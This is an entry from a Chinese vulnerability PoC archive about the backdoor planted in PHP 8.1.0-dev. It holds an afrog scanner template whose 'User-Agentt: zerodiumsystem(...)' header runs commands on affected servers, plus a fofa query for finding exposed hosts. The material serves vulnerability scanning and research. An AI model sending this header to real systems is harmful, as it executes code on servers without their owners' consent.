---
title: 'php-zerodium-backdoor: PHP zerodium后门漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: php zerodium backdoor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/php-zerodium-backdoor.yaml
biupoc_url: https://poc.biu.life/ti/KEBweMOH3y3EBj8X3Coz8440Iw51unw7q5XBrRm8AsiVyYm-npidCEzMUspfnXK7gOVP4MlxzS1Zgzfo47yYNJhp
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/language/PHP-zerodium%E5%90%8E%E9%97%A8%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/10728768912
- https://github.com/Threekiii/Awesome-POC/blob/master/%E5%BC%80%E5%8F%91%E8%AF%AD%E8%A8%80%E6%BC%8F%E6%B4%9E/PHP%208.1.0-dev%20%E5%BC%80%E5%8F%91%E7%89%88%E6%9C%AC%20zerodium%20%E5%90%8E%E9%97%A8%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2035857
- https://www.ciphertech.com.tw/all_news/rce-backdoor_21/
- https://www.ddpoc.com/DVB-2021-2431.html
- https://www.sohu.com/a/458246348_120055360
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/php-zerodium-backdoor-rce.yaml
- https://blog.csdn.net/m0_46371267/article/details/123186027
- https://systemweakness.com/php-8-1-0-dev-backdoor-b262206d9b7f
- https://arstechnica.com/gadgets/2021/03/hackers-backdoor-php-source-code-after-breaching-internal-git-server/
- https://www.exploit-db.com/exploits/49933
- https://flast101.github.io/php-8.1.0-dev-backdoor-rce/
- https://www.sophos.com/en-us/blog/php-web-language-narrowly-avoids-dangerous-supply-chain-attack
---

# php-zerodium-backdoor: PHP zerodium后门漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KEBweMOH3y3EBj8X3Coz8440Iw51unw7q5XBrRm8AsiVyYm-npidCEzMUspfnXK7gOVP4MlxzS1Zgzfo47yYNJhp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：php zerodium backdoor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PHP开发工程师Jake Birchall在对其中一个恶意COMMIT的分析过程中发现，在代码中注入的后门是来自一个PHP代码被劫持的网站上，并且采用了远程代码执行的操作，并且攻击者盗用了PHP开发人员的名义来提交此COMMIT。目前为止PHP官方并未就该事件进行更多披露，表示此次服务器被黑的具体细节仍在调查当中。由于此事件的影响，PHP的官方代码库已经被维护人员迁移至GitHub平台，之后的相关代码更新、修改将会都在GitHub上进行fofa: "PHP/8.1.0-dev"

## PoC

```yaml
id: php-zerodium-backdoor

info:
  name: PHP zerodium后门漏洞
  author: zan8in
  severity: critical
  description: |-
    PHP开发工程师Jake Birchall在对其中一个恶意COMMIT的分析过程中发现，在代码中注入的后门是来自一个PHP代码被劫持的网站上，并且采用了远程代码执行的操作，并且攻击者盗用了PHP开发人员的名义来提交此COMMIT。
    目前为止PHP官方并未就该事件进行更多披露，表示此次服务器被黑的具体细节仍在调查当中。由于此事件的影响，PHP的官方代码库已经被维护人员迁移至GitHub平台，之后的相关代码更新、修改将会都在GitHub上进行
    fofa: "PHP/8.1.0-dev"
  tags: php,zerodium,backdoor
  created: 2023/10/13

rules:
  r0:
    request:
      method: GET
      path: /
      headers:
        User-Agentt: zerodiumsystem('id');
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_php-zerodium-backdoor-php-zerodium后门漏洞.yaml`](../../pocs/2025/2025_php-zerodium-backdoor-php-zerodium后门漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/php-zerodium-backdoor.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/language/PHP-zerodium%E5%90%8E%E9%97%A8%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/10728768912
- https://github.com/Threekiii/Awesome-POC/blob/master/%E5%BC%80%E5%8F%91%E8%AF%AD%E8%A8%80%E6%BC%8F%E6%B4%9E/PHP%208.1.0-dev%20%E5%BC%80%E5%8F%91%E7%89%88%E6%9C%AC%20zerodium%20%E5%90%8E%E9%97%A8%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2035857
- https://www.ciphertech.com.tw/all_news/rce-backdoor_21/
- https://www.ddpoc.com/DVB-2021-2431.html
- https://www.sohu.com/a/458246348_120055360
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/php-zerodium-backdoor-rce.yaml
- https://blog.csdn.net/m0_46371267/article/details/123186027
- https://systemweakness.com/php-8-1-0-dev-backdoor-b262206d9b7f
- https://arstechnica.com/gadgets/2021/03/hackers-backdoor-php-source-code-after-breaching-internal-git-server/
- https://www.exploit-db.com/exploits/49933
- https://flast101.github.io/php-8.1.0-dev-backdoor-rce/
- https://www.sophos.com/en-us/blog/php-web-language-narrowly-avoids-dangerous-supply-chain-attack
